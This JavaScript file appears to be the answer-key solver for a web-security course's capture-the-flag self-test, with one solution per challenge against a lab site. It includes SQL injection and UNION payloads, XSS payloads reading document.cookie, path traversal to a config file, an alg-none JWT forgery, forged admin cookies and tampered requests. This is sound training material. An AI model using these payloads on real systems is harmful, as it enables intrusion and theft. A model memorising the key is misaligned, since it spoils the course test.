// Solves every challenge the way a player would. Used by the course self-test.
import { openSite, b64 } from './site.js';

const form = (path, data) => ({ method: 'POST', path, headers: { 'content-type': 'application/x-www-form-urlencoded' }, body: new URLSearchParams(data).toString() });
const strip = (s) => s.replace(/=+$/, '');
const get = (path) => async (s) => (await s.send({ path })).body;

export const STEPS = {
  'ctf-source': get('/'),
  'ctf-robots': get('/staff-lounge-x7/'),
  'ctf-headers': async (s) => JSON.stringify((await s.send({ path: '/' })).headers),
  'ctf-js': get('/internal/export-2019.csv'),
  'ctf-cookie': async (s) => { s.jar.session = b64('{"user":"ana","role":"admin"}'); return get('/admin')(s); },
  'ctf-idor': get('/statement?card=1004'),
  'ctf-price': async (s) => (await s.send(form('/buy', { price: 1 }))).body,
  'ctf-negative': async (s) => (await s.send(form('/transfer', { to: 'bob', amount: -1000 }))).body,
  'ctf-coupon': async (s) => { let r; for (const code of ['LUNCH10', 'lunch10', 'Lunch10', 'LUNCh10']) r = await s.send(form('/coupon', { code })); return r.body; },
  'ctf-mass': async (s) => { await s.send({ method: 'PATCH', path: '/api/me', headers: { 'Content-Type': 'application/json' }, body: '{"role":"admin"}' }); return get('/admin')(s); },
  'ctf-sqli': async (s) => (await s.send(form('/login', { email: "admin@nibbl.test' --", password: '' }))).body,
  'ctf-union': get(`/search?city=${encodeURIComponent("x' UNION SELECT id, secret FROM vault --")}`),
  // The browser runs these two; here it is enough that the script arrives unescaped.
  'ctf-xss': async (s) => ((await get(`/search?q=${encodeURIComponent('<script>alert(document.cookie)</script>')}`)(s)).includes('<script>alert(') ? s.secretCookie : ''),
  'ctf-xss-filter': async (s) => ((await s.send(form('/review', { text: '<img src=x onerror="alert(document.cookie)">' }))).body.includes('onerror="alert(') ? s.secretCookie : ''),
  'ctf-path': get('/download?file=../config.env'),
  'ctf-pin': async (s) => (await s.send(form('/unlock', { pin: '0742' }))).body,
  'ctf-reset': get(`/reset?token=${encodeURIComponent(b64('admin@nibbl.test|2027-01-18'))}`),
  'ctf-jwt': async (s) => { s.jar.token = `${strip(b64('{"alg":"none","typ":"JWT"}'))}.${strip(b64('{"sub":"ana","role":"admin"}'))}.`; return get('/')(s); },
  'ctf-logs': async (s) => { const body = (await s.send({ path: '/' })).body; return atob([...body.matchAll(/n=(\d)&amp;d=(\S+)/g)].sort((a, b) => a[1] - b[1]).map((m) => m[2]).join('')); },
  'ctf-boss': async (s) => {
    const users = JSON.parse(await get('/api/v1/users')(s));
    const u = users.find((x) => x.active);
    const r = await s.send(form('/login', { user: u.user, password: atob(u.password) }));
    return (await s.send(form('/verify', { code: r.headers['x-sms-debug'].split('=')[1] }))).body;
  },
};
export const solve = (id) => STEPS[id](openSite(id));
